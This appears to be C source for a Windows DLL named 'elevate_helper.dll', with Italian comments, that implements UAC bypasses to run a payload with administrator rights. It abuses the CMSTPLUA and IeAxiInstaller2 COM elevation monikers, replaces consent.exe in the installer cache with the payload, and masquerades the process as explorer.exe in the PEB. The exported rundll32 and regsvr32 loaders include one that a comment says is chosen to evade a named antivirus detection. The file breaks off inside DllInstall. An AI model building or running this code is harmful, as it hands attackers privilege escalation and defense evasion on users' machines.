#include <windows.h>
#include <objbase.h>
#include <oleauto.h>

// ── GUIDs ─────────────────────────────────────────────────────────────────────

// ICMLuaUtil {6EDD6D74-C007-4E75-B76A-E5740995E24C}  (CMSTPLUA — patchato Win11 24H2)
static const IID IID_ICMLuaUtilLocal =
    {0x6EDD6D74, 0xC007, 0x4E75, {0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C}};

// IEAxiAdminInstaller {9AEA8A59-E0C9-40F1-87DD-757061D56177}
static const IID IID_IEAxiAdminInstaller =
    {0x9AEA8A59, 0xE0C9, 0x40F1, {0x87, 0xDD, 0x75, 0x70, 0x61, 0xD5, 0x61, 0x77}};

// IEAxiInstaller2 {BC0EC710-A3ED-4F99-B14F-5FD59FDACEA3}
static const IID IID_IEAxiInstaller2 =
    {0xBC0EC710, 0xA3ED, 0x4F99, {0xB1, 0x4F, 0x5F, 0xD5, 0x9F, 0xDA, 0xCE, 0xA3}};

static const IID IID_IUnknownLocal =
    {0x00000000, 0x0000, 0x0000, {0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}};

// IFileOperation {947AAB5F-0A5C-4C13-B4D6-4BF7836FC9F8}
static const IID IID_IFileOperation_Local =
    {0x947AAB5F, 0x0A5C, 0x4C13, {0xB4, 0xD6, 0x4B, 0xF7, 0x83, 0x6F, 0xC9, 0xF8}};
// IShellItem {43826D1E-E718-42EE-BC55-A1E261C37BFE}
static const IID IID_IShellItem_Local =
    {0x43826D1E, 0xE718, 0x42EE, {0xBC, 0x55, 0xA1, 0xE2, 0x61, 0xC3, 0x7B, 0xFE}};
#ifndef FOFX_NOCOPYHOOKS
#define FOFX_NOCOPYHOOKS       0x00800000u
#endif
#ifndef FOFX_REQUIREELEVATION
#define FOFX_REQUIREELEVATION  0x10000000u
#endif

// ── vtable function pointer types ─────────────────────────────────────────────

typedef HRESULT (STDMETHODCALLTYPE *pfnQueryInterface)(void*, REFIID, void**);
typedef ULONG   (STDMETHODCALLTYPE *pfnRelease)(void*);
typedef HRESULT (STDMETHODCALLTYPE *pfnShellExec)(void*, LPCWSTR, LPCWSTR, LPCWSTR, DWORD, DWORD);
// InitializeAdminInstaller(self, providerName, unknown0, outGuid)
typedef HRESULT (STDMETHODCALLTYPE *pfnInitAdminInstaller)(void*, LPCOLESTR, DWORD, BSTR*);
// VerifyFile(self, guid, hwnd, f1, f2, unknown, uiChoice, uiCtx, iid, outPath, certSz, certData)
typedef HRESULT (STDMETHODCALLTYPE *pfnVerifyFile)(void*, BSTR, HWND, BSTR, BSTR, BSTR,
                                                    ULONG, ULONG, REFIID, BSTR*, PULONG, void**);
// RunSetupCommand(self, guid, hwnd, cmd, section, dir, title, flags, hProc)
typedef HRESULT (STDMETHODCALLTYPE *pfnRunSetupCmd)(void*, BSTR, HWND, BSTR, BSTR, BSTR, BSTR,
                                                     ULONG, PHANDLE);
// IFileOperation vtbl
typedef HRESULT (STDMETHODCALLTYPE *pfnSetOperationFlags)(void*, DWORD);
typedef HRESULT (STDMETHODCALLTYPE *pfnMoveItem)(void*, void*, void*, LPCWSTR, void*);
typedef HRESULT (STDMETHODCALLTYPE *pfnDeleteItem)(void*, void*, void*);
typedef HRESULT (STDMETHODCALLTYPE *pfnPerformOperations)(void*);
typedef HRESULT (STDMETHODCALLTYPE *pfnGetAnyOperationsAborted)(void*, BOOL*);
// SHCreateItemFromParsingName — caricata runtime da shell32.dll
typedef HRESULT (*pfnSHCreateItemFromParsingName_t)(PCWSTR, void*, REFIID, void**);

// ── Debug log ─────────────────────────────────────────────────────────────────

static void write_log_a(LPCSTR msg) {
    // GetTempPathA ritorna %TEMP% dell'utente corrente — sempre scrivibile
    char logPath[MAX_PATH];
    DWORD n = GetTempPathA(MAX_PATH - 32, logPath);
    if (!n) { logPath[0] = 'C'; logPath[1] = ':'; logPath[2] = '\\'; logPath[3] = '\0'; n = 3; }
    if (logPath[n-1] != '\\') { logPath[n++] = '\\'; }
    const char *fname = "elevate_debug.txt";
    for (int i = 0; fname[i]; i++) logPath[n++] = fname[i];
    logPath[n] = '\0';
    HANDLE h = CreateFileA(logPath, FILE_APPEND_DATA,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_ALWAYS, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w; int msgLen = 0;
    while (msg[msgLen]) msgLen++;
    WriteFile(h, msg, msgLen, &w, NULL);
    WriteFile(h, "\r\n", 2, &w, NULL);
    CloseHandle(h);
}

static void write_log(LPCWSTR msg) {
    char buf[512]; int i = 0;
    while (msg[i] && i < 510) { buf[i] = (char)(msg[i] & 0x7F); i++; }
    buf[i] = '\0';
    write_log_a(buf);
}

static void log_hr(LPCWSTR label, HRESULT hr) {
    char buf[160]; char hex[16];
    unsigned u = (unsigned)hr;
    int i = 15; hex[15] = '\0';
    if (u == 0) { hex[--i] = '0'; }
    else { while (u && i > 0) { int d = u & 0xF; hex[--i] = d < 10 ? (char)('0'+d) : (char)('A'+d-10); u >>= 4; } }
    int li = 0;
    while (label[li] && li < 100) { buf[li] = (char)(label[li] & 0x7F); li++; }
    buf[li++] = '='; buf[li++] = '0'; buf[li++] = 'x';
    int hi = i; while (hex[hi]) { buf[li++] = hex[hi++]; }
    buf[li] = '\0';
    write_log_a(buf);
}

static HRESULT verify_copy_contents(LPCWSTR srcPath, LPCWSTR dstPath) {
    HANDLE src = INVALID_HANDLE_VALUE, dst = INVALID_HANDLE_VALUE;
    LARGE_INTEGER srcSize, dstSize;
    BYTE *srcBuffer = NULL, *dstBuffer = NULL;
    HRESULT hr = E_FAIL;

    src = CreateFileW(srcPath, GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (src == INVALID_HANDLE_VALUE)
        return HRESULT_FROM_WIN32(GetLastError());
    dst = CreateFileW(dstPath, GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (dst == INVALID_HANDLE_VALUE) {
        hr = HRESULT_FROM_WIN32(GetLastError());
        CloseHandle(src);
        return hr;
    }
    if (!GetFileSizeEx(src, &srcSize) || !GetFileSizeEx(dst, &dstSize))
        hr = HRESULT_FROM_WIN32(GetLastError());
    else if (srcSize.QuadPart != dstSize.QuadPart) {
        hr = HRESULT_FROM_WIN32(ERROR_INVALID_DATA);
    } else {
        const DWORD bufferSize = 65536;
        srcBuffer = (BYTE *)HeapAlloc(GetProcessHeap(), 0, bufferSize);
        dstBuffer = (BYTE *)HeapAlloc(GetProcessHeap(), 0, bufferSize);
        if (!srcBuffer || !dstBuffer) {
            hr = E_OUTOFMEMORY;
        } else {
            hr = S_OK;
            for (;;) {
                DWORD srcRead = 0, dstRead = 0;
                if (!ReadFile(src, srcBuffer, bufferSize, &srcRead, NULL) ||
                    !ReadFile(dst, dstBuffer, bufferSize, &dstRead, NULL)) {
                    hr = HRESULT_FROM_WIN32(GetLastError());
                    break;
                }
                if (srcRead != dstRead) {
                    hr = HRESULT_FROM_WIN32(ERROR_INVALID_DATA);
                    break;
                }
                if (!srcRead)
                    break;
                for (DWORD i = 0; i < srcRead; i++) {
                    if (srcBuffer[i] != dstBuffer[i]) {
                        hr = HRESULT_FROM_WIN32(ERROR_CRC);
                        break;
                    }
                }
                if (FAILED(hr))
                    break;
            }
        }
    }
    if (dstBuffer) HeapFree(GetProcessHeap(), 0, dstBuffer);
    if (srcBuffer) HeapFree(GetProcessHeap(), 0, srcBuffer);
    CloseHandle(dst);
    CloseHandle(src);
    return hr;
}

// ── Elevated cache replacement: exact method-64 sequence ─────────────────────

typedef struct _LOCAL_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} LOCAL_UNICODE_STRING;

typedef struct _LOCAL_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    ULONG Padding;
    LOCAL_UNICODE_STRING FullDllName;
    LOCAL_UNICODE_STRING BaseDllName;
} LOCAL_LDR_DATA_TABLE_ENTRY;

typedef struct _MASQUERADE_CONTEXT {
    PVOID ImageBase;
    BOOL Restore;
    BOOL LdrEntryFound;
    LOCAL_UNICODE_STRING OriginalImagePath;
    LOCAL_UNICODE_STRING OriginalCommandLine;
    LOCAL_UNICODE_STRING OriginalFullDllName;
    LOCAL_UNICODE_STRING OriginalBaseDllName;
    LOCAL_UNICODE_STRING *ImagePath;
    LOCAL_UNICODE_STRING *CommandLine;
    WCHAR FakeFullPath[MAX_PATH];
    WCHAR *FakeBaseName;
} MASQUERADE_CONTEXT;

typedef VOID (NTAPI *pfnLdrEnumCallback)(LOCAL_LDR_DATA_TABLE_ENTRY*, PVOID, BOOLEAN*);
typedef LONG (NTAPI *pfnLdrEnumerateLoadedModules)(ULONG, pfnLdrEnumCallback, PVOID);
typedef VOID (NTAPI *pfnRtlPebLock)(VOID);

static void init_unicode_string(LOCAL_UNICODE_STRING *value, PWSTR buffer) {
    value->Buffer = buffer;
    value->Length = (USHORT)(lstrlenW(buffer) * sizeof(WCHAR));
    value->MaximumLength = value->Length + (USHORT)sizeof(WCHAR);
}

static VOID NTAPI masquerade_ldr_callback(
    LOCAL_LDR_DATA_TABLE_ENTRY *entry,
    PVOID parameter,
    BOOLEAN *stop)
{
    MASQUERADE_CONTEXT *context = (MASQUERADE_CONTEXT *)parameter;
    if (entry->DllBase != context->ImageBase) {
        *stop = FALSE;
        return;
    }

    if (context->Restore) {
        if (context->LdrEntryFound) {
            entry->FullDllName = context->OriginalFullDllName;
            entry->BaseDllName = context->OriginalBaseDllName;
        }
    } else {
        context->OriginalFullDllName = entry->FullDllName;
        context->OriginalBaseDllName = entry->BaseDllName;
        init_unicode_string(&entry->FullDllName, context->FakeFullPath);
        init_unicode_string(&entry->BaseDllName, context->FakeBaseName);
        context->LdrEntryFound = TRUE;
    }
    *stop = TRUE;
}

static HRESULT set_process_masquerade(MASQUERADE_CONTEXT *context, BOOL restore) {
    BYTE *peb = (BYTE *)__readgsqword(0x60);
    BYTE *params = *(BYTE **)(peb + 0x20);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    pfnLdrEnumerateLoadedModules enumerate;
    pfnRtlPebLock acquireLock, releaseLock;

    if (!ntdll || !params)
        return E_FAIL;
    enumerate = (pfnLdrEnumerateLoadedModules)GetProcAddress(ntdll,
        "LdrEnumerateLoadedModules");
    acquireLock = (pfnRtlPebLock)GetProcAddress(ntdll, "RtlAcquirePebLock");
    releaseLock = (pfnRtlPebLock)GetProcAddress(ntdll, "RtlReleasePebLock");
    if (!enumerate || !acquireLock || !releaseLock)
        return E_NOTIMPL;

    context->Restore = restore;
    context->ImagePath = (LOCAL_UNICODE_STRING *)(params + 0x60);
    context->CommandLine = (LOCAL_UNICODE_STRING *)(params + 0x70);
    acquireLock();
    if (restore) {
        *context->ImagePath = context->OriginalImagePath;
        *context->CommandLine = context->OriginalCommandLine;
    } else {
        context->OriginalImagePath = *context->ImagePath;
        context->OriginalCommandLine = *context->CommandLine;
        init_unicode_string(context->ImagePath, context->FakeFullPath);
        init_unicode_string(context->CommandLine, context->FakeBaseName);
    }
    releaseLock();

    enumerate(0, masquerade_ldr_callback, context);
    if (!restore && !context->LdrEntryFound) {
        context->Restore = TRUE;
        acquireLock();
        *context->ImagePath = context->OriginalImagePath;
        *context->CommandLine = context->OriginalCommandLine;
        releaseLock();
        return E_FAIL;
    }
    return S_OK;
}

static HRESULT allocate_elevated_file_operation(void **fileOperation) {
    static const WCHAR moniker[] =
        L"Elevation:Administrator!new:{3AD05575-8857-4850-9277-11B85BDB8E09}";
    BIND_OPTS3 options;
    ZeroMemory(&options, sizeof(options));
    options.cbStruct = sizeof(options);
    options.dwClassContext = CLSCTX_LOCAL_SERVER;
    *fileOperation = NULL;
    return CoGetObject(moniker, (BIND_OPTS *)&options,
        &IID_IFileOperation_Local, fileOperation);
}

static HRESULT finish_file_operation(void *fileOperation, LPCWSTR label) {
    void **vtable = *(void ***)fileOperation;
    BOOL aborted = FALSE;
    HRESULT hr = ((pfnPerformOperations)vtable[21])(fileOperation);
    log_hr(label, hr);
    if (SUCCEEDED(hr)) {
        HRESULT abortHr = ((pfnGetAnyOperationsAborted)vtable[22])(
            fileOperation, &aborted);
        log_hr(L"ElevReplace:GetAnyOperationsAborted", abortHr);
        if (FAILED(abortHr))
            return abortHr;
        if (aborted)
            return HRESULT_FROM_WIN32(ERROR_CANCELLED);
    }
    return hr;
}

static void release_com_object(void **object) {
    if (*object) {
        void **vtable = *(void ***)*object;
        ((pfnRelease)vtable[2])(*object);
        *object = NULL;
    }
}

static HRESULT elevated_copy_file(LPCWSTR srcPath, LPCWSTR dstPath) {
    HRESULT hr = E_FAIL;
    void *fileOperation = NULL, *item = NULL, *source = NULL, *destination = NULL;
    HMODULE shell32 = NULL;
    pfnSHCreateItemFromParsingName_t createShellItem = NULL;
    MASQUERADE_CONTEXT masquerade;
    WCHAR destinationDirectory[MAX_PATH] = {0};
    WCHAR stagingPath[MAX_PATH] = {0};
    LPCWSTR destinationName = dstPath;
    DWORD operationFlags = FOF_NOCONFIRMATION |
        FOFX_NOCOPYHOOKS | FOFX_REQUIREELEVATION;
    BOOL masqueradeApplied = FALSE;
    int destinationLength, lastSlash, stagingLength;

    ZeroMemory(&masquerade, sizeof(masquerade));
    lstrcpyW(masquerade.FakeFullPath, L"C:\\Windows\\explorer.exe");
    masquerade.FakeBaseName = masquerade.FakeFullPath;
    for (WCHAR *cursor = masquerade.FakeFullPath; *cursor; cursor++)
        if (*cursor == L'\\') masquerade.FakeBaseName = cursor + 1;
    masquerade.ImageBase = GetModuleHandleW(NULL);

    destinationLength = lstrlenW(dstPath);
    if (destinationLength <= 0 || destinationLength >= MAX_PATH)
        return E_INVALIDARG;
    for (int index = 0; index < destinationLength; index++)
        destinationDirectory[index] = dstPath[index];
    lastSlash = destinationLength - 1;
    while (lastSlash > 0 && destinationDirectory[lastSlash] != L'\\') lastSlash--;
    if (destinationDirectory[lastSlash] != L'\\')
        return E_INVALIDARG;
    destinationDirectory[lastSlash] = L'\0';
    destinationName = dstPath + lastSlash + 1;

    stagingLength = (int)GetTempPathW(MAX_PATH, stagingPath);
    if (!stagingLength)
        return HRESULT_FROM_WIN32(GetLastError());
    if (stagingLength >= MAX_PATH || stagingLength + lstrlenW(destinationName) >= MAX_PATH)
        return HRESULT_FROM_WIN32(ERROR_INSUFFICIENT_BUFFER);
    lstrcatW(stagingPath, destinationName);
    DeleteFileW(stagingPath);
    if (!CopyFileW(srcPath, stagingPath, FALSE))
        return HRESULT_FROM_WIN32(GetLastError());
    hr = verify_copy_contents(srcPath, stagingPath);
    log_hr(L"ElevReplace:verify staging", hr);
    if (FAILED(hr)) goto cleanup;

    shell32 = LoadLibraryW(L"shell32.dll");
    if (!shell32) { hr = HRESULT_FROM_WIN32(GetLastError()); goto cleanup; }
    createShellItem = (pfnSHCreateItemFromParsingName_t)GetProcAddress(
        shell32, "SHCreateItemFromParsingName");
    if (!createShellItem) { hr = E_NOTIMPL; goto cleanup; }

    hr = set_process_masquerade(&masquerade, FALSE);
    log_hr(L"ElevReplace:masquerade", hr);
    if (FAILED(hr)) goto cleanup;
    masqueradeApplied = TRUE;

    // First operation: delete the protected cache file.
    hr = allocate_elevated_file_operation(&fileOperation);
    log_hr(L"ElevReplace:Delete CoGetObject", hr);
    if (FAILED(hr)) goto cleanup;
    {
        void **vtable = *(void ***)fileOperation;
        hr = ((pfnSetOperationFlags)vtable[5])(fileOperation, operationFlags);
        log_hr(L"ElevReplace:Delete SetFlags", hr);
        if (FAILED(hr)) goto cleanup;
    }
    hr = createShellItem(dstPath, NULL, &IID_IShellItem_Local, &item);
    log_hr(L"ElevReplace:Delete SHCreate", hr);
    if (FAILED(hr)) goto cleanup;
    {
        void **vtable = *(void ***)fileOperation;
        write_log(L"[4/6] Deleting the verified cache file through elevated IFileOperation...");
        hr = ((pfnDeleteItem)vtable[18])(fileOperation, item, NULL);
        log_hr(L"ElevReplace:DeleteItem", hr);
        if (FAILED(hr)) goto cleanup;
    }
    hr = finish_file_operation(fileOperation, L"ElevReplace:Delete PerformOps");
    if (FAILED(hr)) goto cleanup;
    release_com_object(&item);
    release_com_object(&fileOperation);

    // Second operation: move a same-named staging file into the cache directory.
    hr = allocate_elevated_file_operation(&fileOperation);
    log_hr(L"ElevReplace:Move CoGetObject", hr);
    if (FAILED(hr)) goto cleanup;
    {
        void **vtable = *(void ***)fileOperation;
        hr = ((pfnSetOperationFlags)vtable[5])(fileOperation, operationFlags);
        log_hr(L"ElevReplace:Move SetFlags", hr);
        if (FAILED(hr)) goto cleanup;
    }
    hr = createShellItem(stagingPath, NULL, &IID_IShellItem_Local, &source);
    log_hr(L"ElevReplace:Move SHCreate(src)", hr);
    if (FAILED(hr)) goto cleanup;
    hr = createShellItem(destinationDirectory, NULL, &IID_IShellItem_Local, &destination);
    log_hr(L"ElevReplace:Move SHCreate(dst)", hr);
    if (FAILED(hr)) goto cleanup;
    {
        void **vtable = *(void ***)fileOperation;
        write_log(L"[4/6] Moving the same-named staged payload into the cache...");
        hr = ((pfnMoveItem)vtable[14])(fileOperation, source, destination, NULL, NULL);
        log_hr(L"ElevReplace:MoveItem", hr);
        if (FAILED(hr)) goto cleanup;
    }
    hr = finish_file_operation(fileOperation, L"ElevReplace:Move PerformOps");

cleanup:
    release_com_object(&destination);
    release_com_object(&source);
    release_com_object(&item);
    release_com_object(&fileOperation);
    if (masqueradeApplied) {
        HRESULT restoreHr = set_process_masquerade(&masquerade, TRUE);
        log_hr(L"ElevReplace:restore masquerade", restoreHr);
        if (SUCCEEDED(hr) && FAILED(restoreHr)) hr = restoreHr;
    }
    if (shell32) FreeLibrary(shell32);
    if (FAILED(hr)) DeleteFileW(stagingPath);
    return hr;
}

// ── Method A: CMSTPLUA / ICMLuaUtil::ShellExec ───────────────────────────────
// Funziona fino a Win11 23H2. Su 24H2 ritorna 0x80080017 (patchato).

static HRESULT do_elevate_cmstplua(LPCWSTR wpath) {
    static const WCHAR moniker[] =
        L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";

    IUnknown *pUnk = NULL;
    HRESULT hr = CoGetObject(moniker, NULL, &IID_ICMLuaUtilLocal, (void**)&pUnk);
    log_hr(L"CMSTPLUA:CoGetObject", hr);
    if (FAILED(hr) || !pUnk) return hr;

    WCHAR file[MAX_PATH] = {0};
    LPCWSTR params = NULL;
    if (wpath[0] == L'"') {
        LPCWSTR end = wpath + 1;
        while (*end && *end != L'"') end++;
        int n = (int)(end - wpath - 1);
        if (n > 0 && n < MAX_PATH)
            for (int i = 0; i < n; i++) file[i] = wpath[i + 1];
        if (*end == L'"' && *(end+1) == L' ') params = end + 2;
    } else {
        LPCWSTR sp = wpath;
        while (*sp && *sp != L' ') sp++;
        int n = (int)(sp - wpath);
        if (n < MAX_PATH)
            for (int i = 0; i < n; i++) file[i] = wpath[i];
        if (*sp == L' ') params = sp + 1;
    }

    LPCWSTR target = file[0] ? file : wpath;
    write_log(L"CMSTPLUA:ShellExec->"); write_log(target);

    void **vtbl = *(void***)pUnk;
    pfnShellExec fnShell = (pfnShellExec)vtbl[14];
    HRESULT shr = E_POINTER;
    if (fnShell) shr = fnShell(pUnk, target, params, NULL, 0, SW_HIDE);
    log_hr(L"CMSTPLUA:ShellExec", shr);

    pfnRelease fnRel = (pfnRelease)vtbl[2];
    if (fnRel) fnRel(pUnk);
    return SUCCEEDED(shr) ? S_OK : shr;
}

// ── Method B: IeAxiInstaller2 / ActiveX Install Broker ───────────────────────
// CLSID {BDB57FF2-79B9-4205-9447-F5FE85F37312} = ieinstal.exe
// Tecnica: VerifyFile(consent.exe) → tmp copy → replace con payload → RunSetupCommand
// NOTA: payloadPath deve essere un EXE standalone (no args via RunSetupCommand).
//       Usa un wrapper EXE o payload che legge istruzioni da file.

static HRESULT do_elevate_ieaxi(LPCWSTR payloadPath) {
    static const WCHAR moniker[] =
        L"Elevation:Administrator!new:{BDB57FF2-79B9-4205-9447-F5FE85F37312}";

    void *pBroker = NULL, *pInstall = NULL;
    BSTR adminUuid = NULL;
    BSTR consentBstr = NULL, cachePath = NULL;
    BSTR emptyBstr = NULL, workdirBstr = NULL;
    ULONG certSize = 0;
    void *certData = NULL;
    HANDLE procHandle = NULL;
    WCHAR consentPath[MAX_PATH] = {0};
    WCHAR tempDir[MAX_PATH] = {0};
    HRESULT hr = E_FAIL;

    write_log(L"=== IeAxiInstaller2 start ===");
    write_log(payloadPath);

    // CoInitializeSecurity — obbligatorio per VerifyFile RPC.
    // Ignora failure: se già chiamato dal host process continuiamo comunque.
    HRESULT hrSec = CoInitializeSecurity(NULL, -1, NULL, NULL,
        RPC_C_AUTHN_LEVEL_CONNECT,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL, 0, NULL);
    log_hr(L"CoInitializeSecurity", hrSec);

    GetSystemDirectoryW(consentPath, MAX_PATH);
    // lstrcatW non disponibile senza -lkernel32 inline — concatena manuale
    WCHAR *p = consentPath;
    while (*p) p++;
    LPCWSTR suffix = L"\\consent.exe";
    while (*suffix) { *p++ = *suffix++; }
    *p = L'\0';

    GetTempPathW(MAX_PATH, tempDir);

    // Step 1: elevation moniker → IIEAdminBrokerObject
    write_log(L"[1/6] Acquiring the IeAxiInstaller2 broker...");
    hr = CoGetObject(moniker, NULL, &IID_IEAxiAdminInstaller, &pBroker);
    log_hr(L"IEAxi:CoGetObject", hr);
    if (FAILED(hr) || !pBroker) goto cleanup;

    // Step 2: InitializeAdminInstaller(self, NULL, 0, &adminUuid)  [vtbl[3]]
    write_log(L"[2/6] Initializing the administrator installer...");
    {
        void **vtbl = *(void***)pBroker;
        pfnInitAdminInstaller fnInit = (pfnInitAdminInstaller)vtbl[3];
        hr = fnInit(pBroker, NULL, 0, &adminUuid);
        log_hr(L"IEAxi:InitializeAdminInstaller", hr);
        if (FAILED(hr)) goto cleanup;
    }

    // Step 3: QI per IEAxiInstaller2
    {
        void **vtbl = *(void***)pBroker;
        pfnQueryInterface fnQI = (pfnQueryInterface)vtbl[0];
        hr = fnQI(pBroker, &IID_IEAxiInstaller2, &pInstall);
        log_hr(L"IEAxi:QI(IEAxiInstaller2)", hr);
        if (FAILED(hr) || !pInstall) goto cleanup;
    }

    // Step 4: VerifyFile(consent.exe) — copia in temp dir con permessi Administrators:modify
    //   vtbl[3] = VerifyFile
    write_log(L"[3/6] Verifying the signed system consent.exe...");
    {
        consentBstr = SysAllocString(consentPath);
        if (!consentBstr) { hr = E_OUTOFMEMORY; goto cleanup; }

        void **vtbl = *(void***)pInstall;
        pfnVerifyFile fnVerify = (pfnVerifyFile)vtbl[3];
        hr = fnVerify(pInstall,
            adminUuid,
            (HWND)INVALID_HANDLE_VALUE,
            consentBstr,       // Unknown0 (path originale)
            consentBstr,       // pcwszFilePath
            NULL,              // Unknown1
            2,                 // WTD_UI_NONE
            3,                 // WTD_UICONTEXT_EXECUTE
            &IID_IUnknownLocal,
            &cachePath,        // out: path file copiato
            &certSize,
            &certData);
        CoTaskMemFree(certData); certData = NULL;
        log_hr(L"IEAxi:VerifyFile", hr);
        if (FAILED(hr) || !cachePath) goto cleanup;
        write_log(L"IEAxi:cachePath="); write_log(cachePath);
    }

    // Step 5: sostituisce il file nella cache con il payload
    // "NOREPLAC" = debug: salta sostituzione (testa RunSetupCommand con consent.exe intatta)
    {
        BOOL bSkipReplace = (payloadPath[0]=='N' && payloadPath[1]=='O' &&
                             payloadPath[2]=='R' && payloadPath[3]=='E' &&
                             payloadPath[4]=='P' && payloadPath[5]=='L' &&
                             payloadPath[6]=='A' && payloadPath[7]=='C' && !payloadPath[8]);
        if (!bSkipReplace) {
            write_log(L"[4/6] Replacing the protected cache entry with the fixed payload...");
            if (DeleteFileW(cachePath))
                log_hr(L"IEAxi:DeleteFile cached original", S_OK);
            else
                log_hr(L"IEAxi:DeleteFile cached original", HRESULT_FROM_WIN32(GetLastError()));
            if (CopyFileW(payloadPath, cachePath, FALSE)) {
                write_log(L"IEAxi:direct CopyFile returned success");
            } else {
                log_hr(L"IEAxi:CopyFile direct err", (HRESULT)GetLastError());
                // Fallback: IFileOperation + PEB masquerade (bypassa Mandatory IL restriction)
                write_log(L"IEAxi:trying elevated IFileOperation copy...");
                hr = elevated_copy_file(payloadPath, cachePath);
                log_hr(L"IEAxi:elevated_copy", hr);
                if (FAILED(hr)) goto cleanup;
            }
            write_log(L"[5/6] Verifying the cached payload byte-for-byte...");
            hr = verify_copy_contents(payloadPath, cachePath);
            log_hr(L"IEAxi:verify copied contents", hr);
            if (FAILED(hr)) {
                write_log(L"IEAxi:cache replacement did not occur; refusing RunSetupCommand");
                goto cleanup;
            }
            write_log(L"IEAxi:payload in cache verified");
        } else {
            write_log(L"IEAxi:NOREPLAC mode - skip replace, consent.exe intatta");
        }
    }

    // Step 6: RunSetupCommand(cachePath) — esegue il payload come High IL
    //   vtbl[4] = RunSetupCommand
    //   NOTA: E_INVALIDARG è il return "di successo" — ieinstal lo ritorna sempre
    {
        write_log(L"[6/6] Calling RunSetupCommand...");
        emptyBstr   = SysAllocString(L"");
        workdirBstr = SysAllocString(tempDir);
        if (!emptyBstr || !workdirBstr) { hr = E_OUTOFMEMORY; goto cleanup; }

        void **vtbl = *(void***)pInstall;
        pfnRunSetupCmd fnRun = (pfnRunSetupCmd)vtbl[4];
        HRESULT runHr = fnRun(pInstall,
            adminUuid,
            NULL,              // hwnd
            cachePath,         // szCmdName = EXE da eseguire
            emptyBstr,         // szInfSection (empty)
            workdirBstr,       // szDir (workdir)
            emptyBstr,         // szTitle (empty)
            4,                 // RSC_FLAG_QUIET
            &procHandle);
        log_hr(L"IEAxi:RunSetupCommand", runHr);
        // E_INVALIDARG = comportamento atteso di ieinstal (successo)
        hr = (runHr == E_INVALIDARG || SUCCEEDED(runHr)) ? S_OK : runHr;
    }

    write_log(L"[done] IeAxiInstaller2 chain completed.");
    write_log(L"=== IeAxiInstaller2 done ===");

cleanup:
    if (emptyBstr)   SysFreeString(emptyBstr);
    if (workdirBstr) SysFreeString(workdirBstr);
    if (consentBstr) SysFreeString(consentBstr);
    if (cachePath) {
        // Cleanup: cancella la directory di cache
        WCHAR cacheDir[1024] = {0};
        WCHAR *cp = cachePath;
        int ci = 0;
        while (*cp && ci < 1022) { cacheDir[ci++] = *cp++; }
        // Trova ultimo backslash
        while (ci > 0 && cacheDir[ci-1] != L'\\') ci--;
        if (ci > 0) { cacheDir[ci-1] = L'\0'; RemoveDirectoryW(cacheDir); }
        SysFreeString(cachePath);
    }
    if (adminUuid)  SysFreeString(adminUuid);
    if (pInstall) { void **v = *(void***)pInstall; pfnRelease r = (pfnRelease)v[2]; if(r) r(pInstall); }
    if (pBroker)  { void **v = *(void***)pBroker;  pfnRelease r = (pfnRelease)v[2]; if(r) r(pBroker); }
    return hr;
}

// ── Elevation dispatcher ──────────────────────────────────────────────────────
// Prova IeAxiInstaller2 prima (Win11 24H2 compatibile), fallback su CMSTPLUA.
// Per IeAxiInstaller2: il payload deve essere un EXE standalone (no cmdline args supportati).
// Per CMSTPLUA: accetta "exe args" completo.

static HRESULT do_elevate(LPCWSTR wpath) {
    write_log(L"=== do_elevate start ===");
    write_log(wpath);

    // Estrai solo il path EXE (senza args) per IeAxiInstaller2
    WCHAR exeOnly[MAX_PATH] = {0};
    if (wpath[0] == L'"') {
        LPCWSTR end = wpath + 1;
        while (*end && *end != L'"') end++;
        int n = (int)(end - wpath - 1);
        if (n > 0 && n < MAX_PATH)
            for (int i = 0; i < n; i++) exeOnly[i] = wpath[i + 1];
    } else {
        LPCWSTR sp = wpath;
        while (*sp && *sp != L' ') sp++;
        int n = (int)(sp - wpath);
        if (n < MAX_PATH)
            for (int i = 0; i < n; i++) exeOnly[i] = wpath[i];
    }
    LPCWSTR payloadExe = exeOnly[0] ? exeOnly : wpath;

    // Prova IeAxiInstaller2
    HRESULT hr = do_elevate_ieaxi(payloadExe);
    if (SUCCEEDED(hr)) return S_OK;
    write_log(L"IeAxiInstaller2 failed, trying CMSTPLUA...");

    // Fallback: CMSTPLUA (funziona su Win11 <24H2)
    hr = do_elevate_cmstplua(wpath);
    return hr;
}

// ── Loader 1: rundll32 ───────────────────────────────────────────────────────
__declspec(dllexport) void CALLBACK RunPayload(HWND hWnd, HINSTANCE hInst, LPSTR lpszCmdLine, int nCmdShow) {
    if (!lpszCmdLine || !*lpszCmdLine) return;
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != (HRESULT)0x80010106) return;
    WCHAR wpath[MAX_PATH] = {0};
    char *cmd = lpszCmdLine;
    while (*cmd == ' ') cmd++;
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wpath, MAX_PATH);
    do_elevate(wpath);
    CoUninitialize();
}

// ── Loader 2: regsvr32 /s /n /i:"C:\payload.exe" elevate_helper.dll ──────────
// Bypassa Behavior:Win32/RunDllExec.SA (rule specifica rundll32)
__declspec(dllexport) HRESULT WINAPI DllInstall(BOOL bInstall, LPCWSTR pszCmdLine) {
    write_log(L"=== DllInstall called ===");
    write_log(pszCmdLine ? pszCmdLine : L"(null cmdline)");
    if (!pszCmdLine || !*pszCmdLine) return E_INVALIDARG;
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    log_hr(L"CoInitializeEx", hr);
